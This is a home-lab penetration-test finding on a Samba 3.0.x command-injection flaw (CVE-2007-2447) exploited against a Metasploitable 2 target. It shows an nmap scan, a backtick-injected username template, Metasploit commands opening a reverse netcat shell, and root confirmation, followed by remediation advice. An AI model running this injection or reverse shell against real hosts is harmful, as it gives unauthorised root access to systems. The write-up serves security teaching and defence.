# Pentest Finding — Samba "username map script" Command Injection

**Engagement:** Home lab / Metasploitable 2
**Date:** 23 December 2026
**Tester:** Harshit Gupta
**Target:** `192.168.56.101` (Metasploitable 2) — isolated host-only lab network

---

## Summary

The target runs a vulnerable **Samba 3.0.x** server with the `username map script` option enabled (CVE-2007-2447). Samba passes the supplied username to the system shell **without sanitising it**, so shell metacharacters in the username are executed on the host. Because `smbd` runs as root, this gives **unauthenticated remote root command execution**. A reverse shell was obtained and confirmed as `uid=0(root)`.

| | |
|---|---|
| **Severity** | 🔴 Critical (CVSS 3.1 ~10.0) |
| **CVE** | CVE-2007-2447 |
| **Vulnerability class** | OS command injection (improper input sanitisation) |
| **Affected service** | Samba smbd 3.0.x on `192.168.56.101` — `139/tcp`, `445/tcp` |
| **Access gained** | Root (uid=0) |
| **Auth required** | None |

---

## 1. Discovery

```
sudo nmap -sV -p 139,445 192.168.56.101

PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

> *Evidence: `01-nmap-samba.png`*

Samba 3.0.x with `username map script` is known-vulnerable, so it was selected for exploitation.

## 2. Root cause

When the `username map script` option is configured, Samba takes the **username** provided during session setup and passes it to `/bin/sh` to run the mapping script. The input is not sanitised, so a username containing shell metacharacters (backticks, `;`, `&`) is executed as a command. For example a username of the form:

```
/=`nohup <command>`
```

causes `<command>` to run on the server as root. This is a classic **OS command injection**: untrusted input reaching a command interpreter unescaped.

## 3. Exploitation (Metasploit)

```
msf > use exploit/multi/samba/usermap_script
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf > set RHOSTS 192.168.56.101
msf > set LHOST 192.168.56.102
msf > exploit

[*] Started reverse TCP handler on 192.168.56.102:4444
[*] Command shell session 1 opened (192.168.56.102:4444 -> 192.168.56.101:51892)
```

The module injects the malicious username and catches the resulting **reverse shell** (the target connects back to the attacker on port 4444 — this is why `LHOST` is required, unlike the vsftpd *bind* shell).

**Confirmation of root access:**
```
whoami    -> root
id        -> uid=0(root) gid=0(root)
hostname  -> metasploitable
```

> *Evidence: `02-samba-root.png`*

---

## Impact

Full, unauthenticated root compromise of the host over the network. An attacker could read or modify any file, dump and crack credentials, install persistence or malware, and pivot to other systems. Command injection in a root-run service is among the most severe vulnerability types.

## Remediation

1. **Patch Samba.** CVE-2007-2447 is fixed in Samba 3.0.25 and later; upgrade to a current supported release.
2. **Disable or secure `username map script`.** Avoid passing untrusted input to a shell; if mapping is required, use a static `username map` file instead of a script.
3. **General fix for the bug class — sanitise input.** Never pass user-controlled data to a command interpreter unescaped. Use parameterised APIs and strict allow-list validation.
4. **Restrict exposure.** Limit SMB (139/445) to trusted networks via firewall rules; never expose it to the internet.
5. **Run services with least privilege** so a compromise of the service does not immediately grant root.

## References

- CVE-2007-2447
- Samba security advisory, "username map script" remote command execution (May 2007)
